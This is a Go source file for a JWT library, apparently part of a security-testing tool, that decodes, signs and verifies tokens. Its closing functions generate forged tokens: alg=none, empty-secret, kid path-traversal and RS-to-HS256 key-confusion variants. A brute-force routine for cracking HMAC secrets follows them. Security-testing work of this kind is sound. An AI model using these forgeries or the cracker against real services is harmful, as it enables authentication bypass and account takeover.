// Package jwt decodes, verifies and forges JSON Web Tokens for authorised
// testing — inspecting what a token carries, re-signing it with a known
// secret, or stripping the signature to probe "none"-algorithm acceptance.
// Standard library only.
package jwt

import (
	"bytes"
	"crypto"
	"crypto/ecdsa"
	"crypto/ed25519"
	"crypto/elliptic"
	"crypto/hmac"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/sha512"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"hash"
	"io"
	"math/big"
	"strings"
)

// maxTokenBytes caps the token size Decode will parse.
const maxTokenBytes = 64 << 10

// Token is a decoded JWT.
type Token struct {
	Header  map[string]any `json:"header"`
	Payload map[string]any `json:"payload"`
	// HeaderJSON/PayloadJSON hold the decoded JSON exactly as it appeared in
	// the token. The maps above decode numbers as json.Number, but a webview
	// re-decodes them as IEEE-754 doubles; round-tripping these strings keeps
	// 64-bit claims (subject IDs, timestamps, nonces) exact in the editor.
	HeaderJSON  string `json:"headerJson"`
	PayloadJSON string `json:"payloadJson"`
	Algorithm   string `json:"alg"`
	// SignedParts holds the two ASCII segments the signature covers.
	SignedParts [2]string `json:"-"`
	Signature   []byte    `json:"-"`
	Unsigned    bool      `json:"unsigned"`
}

// Decode parses token without verifying the signature. Three dot-separated
// parts are required; "none"-algorithm tokens may carry an empty signature.
func Decode(token string) (*Token, error) {
	if len(token) > maxTokenBytes {
		return nil, errors.New("jwt: token exceeds 64 KiB")
	}
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil, fmt.Errorf("jwt: want 3 parts, got %d", len(parts))
	}
	hb, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return nil, fmt.Errorf("jwt: bad header encoding: %w", err)
	}
	pb, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil, fmt.Errorf("jwt: bad payload encoding: %w", err)
	}
	var header, payload map[string]any
	if err := unmarshalObject(hb, &header); err != nil {
		return nil, fmt.Errorf("jwt: bad header JSON: %w", err)
	}
	if err := unmarshalObject(pb, &payload); err != nil {
		return nil, fmt.Errorf("jwt: bad payload JSON: %w", err)
	}
	alg, _ := header["alg"].(string)
	if alg == "" {
		return nil, errors.New("jwt: header has no alg")
	}
	t := &Token{
		Header: header, Payload: payload,
		HeaderJSON: string(hb), PayloadJSON: string(pb), Algorithm: alg,
	}
	t.SignedParts = [2]string{parts[0], parts[1]}
	if parts[2] == "" {
		t.Unsigned = true
		if !strings.EqualFold(alg, "none") {
			return nil, errors.New("jwt: empty signature with non-none alg")
		}
		return t, nil
	}
	sig, err := base64.RawURLEncoding.DecodeString(parts[2])
	if err != nil {
		return nil, fmt.Errorf("jwt: bad signature encoding: %w", err)
	}
	t.Signature = sig
	return t, nil
}

// hashFor maps HMAC algs to constructors.
func hashFor(alg string) (func() hash.Hash, error) {
	switch strings.ToUpper(alg) {
	case "HS256":
		return sha256.New, nil
	case "HS384":
		return sha512.New384, nil
	case "HS512":
		return sha512.New, nil
	default:
		return nil, fmt.Errorf("jwt: unsupported HMAC alg %q", alg)
	}
}

func asymSpec(alg string) (kind string, h crypto.Hash, curve elliptic.Curve, err error) {
	switch strings.ToUpper(strings.TrimSpace(alg)) {
	case "RS256":
		return "rsa", crypto.SHA256, nil, nil
	case "RS384":
		return "rsa", crypto.SHA384, nil, nil
	case "RS512":
		return "rsa", crypto.SHA512, nil, nil
	case "PS256":
		return "pss", crypto.SHA256, nil, nil
	case "PS384":
		return "pss", crypto.SHA384, nil, nil
	case "PS512":
		return "pss", crypto.SHA512, nil, nil
	case "ES256":
		return "ec", crypto.SHA256, elliptic.P256(), nil
	case "ES384":
		return "ec", crypto.SHA384, elliptic.P384(), nil
	case "ES512":
		return "ec", crypto.SHA512, elliptic.P521(), nil
	case "EDDSA":
		return "eddsa", 0, nil, nil
	default:
		return "", 0, nil, fmt.Errorf("jwt: unsupported algorithm %q", alg)
	}
}

func isPublicKeyPEM(b []byte) bool {
	s := strings.TrimSpace(string(b))
	return strings.HasPrefix(s, "-----BEGIN PUBLIC KEY-----") ||
		strings.HasPrefix(s, "-----BEGIN RSA PUBLIC KEY-----") ||
		strings.HasPrefix(s, "-----BEGIN EC PUBLIC KEY-----") ||
		strings.HasPrefix(s, "-----BEGIN CERTIFICATE-----")
}

func parsePEMPrivateKey(pemBytes []byte) (any, error) {
	block, _ := pem.Decode(bytes.TrimSpace(pemBytes))
	if block == nil {
		return nil, errors.New("jwt: invalid PEM private key")
	}
	switch block.Type {
	case "RSA PRIVATE KEY":
		return x509.ParsePKCS1PrivateKey(block.Bytes)
	case "EC PRIVATE KEY":
		return x509.ParseECPrivateKey(block.Bytes)
	case "PRIVATE KEY":
		return x509.ParsePKCS8PrivateKey(block.Bytes)
	default:
		return nil, fmt.Errorf("jwt: unsupported private key PEM type %q", block.Type)
	}
}

func parsePEMPublicKey(pemBytes []byte) (any, error) {
	block, _ := pem.Decode(bytes.TrimSpace(pemBytes))
	if block == nil {
		return nil, errors.New("jwt: invalid PEM key")
	}
	switch block.Type {
	case "PUBLIC KEY":
		return x509.ParsePKIXPublicKey(block.Bytes)
	case "RSA PUBLIC KEY":
		return x509.ParsePKCS1PublicKey(block.Bytes)
	case "CERTIFICATE":
		cert, err := x509.ParseCertificate(block.Bytes)
		if err != nil {
			return nil, err
		}
		return cert.PublicKey, nil
	case "RSA PRIVATE KEY":
		k, err := x509.ParsePKCS1PrivateKey(block.Bytes)
		if err != nil {
			return nil, err
		}
		return &k.PublicKey, nil
	case "EC PRIVATE KEY":
		k, err := x509.ParseECPrivateKey(block.Bytes)
		if err != nil {
			return nil, err
		}
		return &k.PublicKey, nil
	case "PRIVATE KEY":
		k, err := x509.ParsePKCS8PrivateKey(block.Bytes)
		if err != nil {
			return nil, err
		}
		if s, ok := k.(crypto.Signer); ok {
			return s.Public(), nil
		}
		return nil, errors.New("jwt: parsed private key has no public key")
	default:
		return nil, fmt.Errorf("jwt: unsupported key PEM type %q", block.Type)
	}
}

// unmarshalObject decodes exactly one JSON object, rejecting trailing data.
// Numbers stay as json.Number so a 64-bit claim is not silently rounded.
func unmarshalObject(data []byte, dst *map[string]any) error {
	dec := json.NewDecoder(bytes.NewReader(data))
	dec.UseNumber()
	if err := dec.Decode(dst); err != nil {
		return err
	}
	var extra json.RawMessage
	if err := dec.Decode(&extra); err != io.EOF {
		if err == nil {
			return errors.New("unexpected data after JSON object")
		}
		return err
	}
	if *dst == nil {
		return errors.New("want a JSON object")
	}
	return nil
}

// Sign builds a token from raw header/payload JSON objects and an explicit
// algorithm. For HS*, secret is the raw HMAC key; for RS*/PS*/ES*/EdDSA, secret
// is a PEM-encoded private key. alg "none" produces an unsigned token.
func Sign(headerJSON, payloadJSON []byte, alg string, secret []byte) (string, error) {
	alg = strings.TrimSpace(alg)
	if alg == "" {
		return "", errors.New("jwt: no alg selected")
	}
	if strings.EqualFold(alg, "none") {
		return SignWithKey(headerJSON, payloadJSON, alg, nil)
	}
	if _, err := hashFor(alg); err == nil {
		return SignWithKey(headerJSON, payloadJSON, alg, secret)
	}
	priv, err := parsePEMPrivateKey(secret)
	if err != nil {
		return "", err
	}
	return SignWithKey(headerJSON, payloadJSON, alg, priv)
}

// SignWithKey builds and signs a JWT using a typed Go key ([]byte for HS*,
// *rsa.PrivateKey for RS*/PS*, *ecdsa.PrivateKey for ES*, ed25519.PrivateKey for EdDSA).
func SignWithKey(headerJSON, payloadJSON []byte, alg string, key any) (string, error) {
	alg = strings.TrimSpace(alg)
	if alg == "" {
		return "", errors.New("jwt: no alg selected")
	}
	var header, payload map[string]any
	if err := unmarshalObject(headerJSON, &header); err != nil {
		return "", fmt.Errorf("jwt: bad header JSON: %w", err)
	}
	if err := unmarshalObject(payloadJSON, &payload); err != nil {
		return "", fmt.Errorf("jwt: bad payload JSON: %w", err)
	}
	header["alg"] = alg
	hb, err := json.Marshal(header)
	if err != nil {
		return "", fmt.Errorf("jwt: marshal header: %w", err)
	}
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", fmt.Errorf("jwt: marshal payload: %w", err)
	}
	head, body := base64.RawURLEncoding.EncodeToString(hb), base64.RawURLEncoding.EncodeToString(pb)
	signingInput := head + "." + body
	if strings.EqualFold(alg, "none") {
		return signingInput + ".", nil
	}
	if hf, err := hashFor(alg); err == nil {
		secret, ok := key.([]byte)
		if !ok {
			return "", errors.New("jwt: HMAC signing requires []byte secret")
		}
		mac := hmac.New(hf, secret)
		mac.Write([]byte(signingInput))
		return signingInput + "." + base64.RawURLEncoding.EncodeToString(mac.Sum(nil)), nil
	}

	kind, h, curve, err := asymSpec(alg)
	if err != nil {
		return "", err
	}
	var sig []byte
	switch kind {
	case "rsa", "pss":
		priv, ok := key.(*rsa.PrivateKey)
		if !ok || priv == nil || priv.N == nil || priv.N.BitLen() < 2048 {
			return "", fmt.Errorf("jwt: %s requires an RSA private key >= 2048 bits", alg)
		}
		digest := h.New()
		digest.Write([]byte(signingInput))
		sum := digest.Sum(nil)
		if kind == "pss" {
			sig, err = rsa.SignPSS(rand.Reader, priv, h, sum, &rsa.PSSOptions{SaltLength: rsa.PSSSaltLengthEqualsHash})
		} else {
			sig, err = rsa.SignPKCS1v15(rand.Reader, priv, h, sum)
		}
	case "ec":
		priv, ok := key.(*ecdsa.PrivateKey)
		if !ok || priv == nil || priv.Curve != curve {
			return "", fmt.Errorf("jwt: %s requires an ECDSA private key on %s", alg, curve.Params().Name)
		}
		digest := h.New()
		digest.Write([]byte(signingInput))
		r, s, signErr := ecdsa.Sign(rand.Reader, priv, digest.Sum(nil))
		if signErr != nil {
			return "", signErr
		}
		coordLen := (curve.Params().BitSize + 7) / 8
		sig = make([]byte, 2*coordLen)
		rb, sb := r.Bytes(), s.Bytes()
		copy(sig[coordLen-len(rb):coordLen], rb)
		copy(sig[2*coordLen-len(sb):], sb)
	case "eddsa":
		priv, ok := key.(ed25519.PrivateKey)
		if !ok || len(priv) != ed25519.PrivateKeySize {
			return "", errors.New("jwt: EdDSA requires an Ed25519 private key")
		}
		sig = ed25519.Sign(priv, []byte(signingInput))
	}
	if err != nil {
		return "", err
	}
	return signingInput + "." + base64.RawURLEncoding.EncodeToString(sig), nil
}

// Verify checks a JWT signature against secret ([]byte for HS*, or PEM-encoded
// public/private key for RS*/PS*/ES*/EdDSA). Rejects unsigned tokens and rejects
// PEM public keys passed for HS* verification to prevent algorithm confusion.
func Verify(token string, secret []byte) (bool, error) {
	t, err := Decode(token)
	if err != nil {
		return false, err
	}
	if t.Unsigned {
		return false, nil
	}
	if _, err := hashFor(t.Algorithm); err == nil {
		if isPublicKeyPEM(secret) {
			return false, errors.New("jwt: refusing PEM public key for HMAC verification (algorithm confusion)")
		}
		return VerifyWithKey(token, secret)
	}
	pub, err := parsePEMPublicKey(secret)
	if err != nil {
		return false, err
	}
	return VerifyWithKey(token, pub)
}

// VerifyWithKey checks a JWT signature against a typed Go key ([]byte for HS*,
// *rsa.PublicKey for RS*/PS*, *ecdsa.PublicKey for ES*, ed25519.PublicKey for EdDSA).
func VerifyWithKey(token string, key any) (bool, error) {
	t, err := Decode(token)
	if err != nil {
		return false, err
	}
	if t.Unsigned {
		return false, nil
	}
	signingInput := []byte(t.SignedParts[0] + "." + t.SignedParts[1])
	if hf, err := hashFor(t.Algorithm); err == nil {
		secret, ok := key.([]byte)
		if !ok {
			return false, errors.New("jwt: HMAC verification requires []byte secret")
		}
		mac := hmac.New(hf, secret)
		mac.Write(signingInput)
		return hmac.Equal(mac.Sum(nil), t.Signature), nil
	}

	kind, h, curve, err := asymSpec(t.Algorithm)
	if err != nil {
		return false, err
	}
	switch kind {
	case "rsa", "pss":
		pub, ok := key.(*rsa.PublicKey)
		if !ok || pub == nil || pub.N == nil || pub.E <= 1 || pub.N.BitLen() < 2048 {
			return false, fmt.Errorf("jwt: %s requires a valid RSA public key >= 2048 bits", t.Algorithm)
		}
		digest := h.New()
		digest.Write(signingInput)
		sum := digest.Sum(nil)
		if kind == "pss" {
			return rsa.VerifyPSS(pub, h, sum, t.Signature, &rsa.PSSOptions{SaltLength: rsa.PSSSaltLengthEqualsHash}) == nil, nil
		}
		return rsa.VerifyPKCS1v15(pub, h, sum, t.Signature) == nil, nil
	case "ec":
		pub, ok := key.(*ecdsa.PublicKey)
		if !ok || pub == nil || pub.Curve != curve || pub.X == nil || pub.Y == nil {
			return false, fmt.Errorf("jwt: %s requires an ECDSA public key on %s", t.Algorithm, curve.Params().Name)
		}
		coordLen := (curve.Params().BitSize + 7) / 8
		if len(t.Signature) != 2*coordLen {
			return false, nil
		}
		r := new(big.Int).SetBytes(t.Signature[:coordLen])
		s := new(big.Int).SetBytes(t.Signature[coordLen:])
		if r.Sign() <= 0 || s.Sign() <= 0 {
			return false, nil
		}
		digest := h.New()
		digest.Write(signingInput)
		return ecdsa.Verify(pub, digest.Sum(nil), r, s), nil
	case "eddsa":
		pub, ok := key.(ed25519.PublicKey)
		if !ok || len(pub) != ed25519.PublicKeySize {
			return false, errors.New("jwt: EdDSA requires an Ed25519 public key")
		}
		return ed25519.Verify(pub, signingInput, t.Signature), nil
	}
	return false, fmt.Errorf("jwt: unsupported algorithm %q", t.Algorithm)
}

// AttackVariant represents a security-test mutation of a JWT token.
type AttackVariant struct {
	Name        string `json:"name"`
	Alg         string `json:"alg"`
	Description string `json:"description"`
	Token       string `json:"token"`
}

// AttackVariants generates standard JWT security test mutations (alg=none variants,
// empty HMAC signature, kid traversal, and optional RS/ES->HS256 key confusion).
func AttackVariants(token, publicPEM string) ([]AttackVariant, error) {
	t, err := Decode(token)
	if err != nil {
		return nil, err
	}
	out := make([]AttackVariant, 0, 6)
	add := func(name, alg, desc, headerJSON, secret string) {
		if tok, sErr := Sign([]byte(headerJSON), []byte(t.PayloadJSON), alg, []byte(secret)); sErr == nil {
			out = append(out, AttackVariant{Name: name, Alg: alg, Description: desc, Token: tok})
		}
	}
	add("alg=none (lowercase)", "none", "Strips signature with alg:none", t.HeaderJSON, "")
	add("alg=None (mixed case)", "None", "Strips signature with case-bypass alg:None", t.HeaderJSON, "")
	add("Empty HMAC secret", "HS256", "Re-signs HS256 using an empty secret key", t.HeaderJSON, "")

	// kid path traversal probe
	var hdrMap map[string]any
	if uErr := unmarshalObject([]byte(t.HeaderJSON), &hdrMap); uErr == nil {
		hdrMap["kid"] = "../../../../dev/null"
		if modHdr, mErr := json.Marshal(hdrMap); mErr == nil {
			add("kid traversal (/dev/null)", "HS256", "Sets header kid=../../../../dev/null with empty HMAC secret", string(modHdr), "")
		}
	}

	// Key confusion (RS/ES/PS -> HS256 using supplied PEM bytes as HMAC key)
	if pem := strings.TrimSpace(publicPEM); pem != "" {
		add("Key Confusion (HS256 + PEM)", "HS256", "Signs HS256 using the supplied RSA/EC public PEM bytes as secret", t.HeaderJSON, pem)
		if !strings.HasSuffix(pem, "\n") {
			add("Key Confusion (HS256 + PEM\\n)", "HS256", "Signs HS256 using PEM with trailing newline", t.HeaderJSON, pem+"\n")
		}
	}
	return out, nil
}

// CrackHMAC tests candidates against an HMAC-signed JWT token and returns the matching secret.
func CrackHMAC(token string, candidates []string) (string, bool, error) {
	t, err := Decode(token)
	if err != nil {
		return "", false, err
	}
	if t.Unsigned {
		return "", false, errors.New("jwt: token is unsigned (alg=none)")
	}
	hf, err := hashFor(t.Algorithm)
	if err != nil {
		return "", false, err
	}
	msg := []byte(t.SignedParts[0] + "." + t.SignedParts[1])
	for _, secret := range candidates {
		mac := hmac.New(hf, []byte(secret))
		mac.Write(msg)
		if hmac.Equal(mac.Sum(nil), t.Signature) {
			return secret, true, nil
		}
	}
	return "", false, nil
}
